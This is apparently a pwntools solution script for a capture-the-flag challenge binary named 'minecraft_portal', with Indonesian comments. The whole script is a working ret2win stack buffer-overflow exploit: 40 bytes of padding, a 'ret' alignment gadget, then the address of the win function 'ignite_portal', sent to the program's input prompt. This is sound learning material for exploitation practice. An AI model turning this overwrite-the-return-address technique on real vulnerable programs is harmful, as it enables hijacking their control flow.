import os
_HERE = os.path.dirname(os.path.abspath(__file__))
_CHALL = os.path.dirname(_HERE)
os.chdir(_CHALL)
_BIN = os.path.join(_CHALL, 'dist', 'minecraft_portal')

from pwn import *

# Context setup (arsitektur x86_64)
context.binary = elf = ELF(_BIN)
context.log_level = 'info'

# Jalankan proses binary lokal
p = process(_BIN)

# 1. Ambil alamat fungsi win/ignite_portal()
ignite_addr = elf.symbols['ignite_portal']
log.info(f"Alamat ignite_portal(): {hex(ignite_addr)}")

# 2. Cari ROP gadget 'ret' buat Stack Alignment (16-byte alignment fix)
rop = ROP(elf)
ret_gadget = rop.find_gadget(['ret'])[0]
log.info(f"Alamat 'ret' gadget: {hex(ret_gadget)}")

# 3. Hitung Offset:
# Buffer (32 byte) + Saved RBP (8 byte) = 40 byte
offset = 40

# 4. Susun Payload
payload = flat(
    b'A' * offset,    # Padding ke Saved RIP
    ret_gadget,       # Extra 'Obsidian Block' (Alignment fix)
    ignite_addr       # Return Address ke ignite_portal()
)

# 5. Kirim Payload
p.sendlineafter(b"Masukkan nama/deskripsi portal kamu: ", payload)

# 6. Interaksi / Ambil Flag
p.interactive()
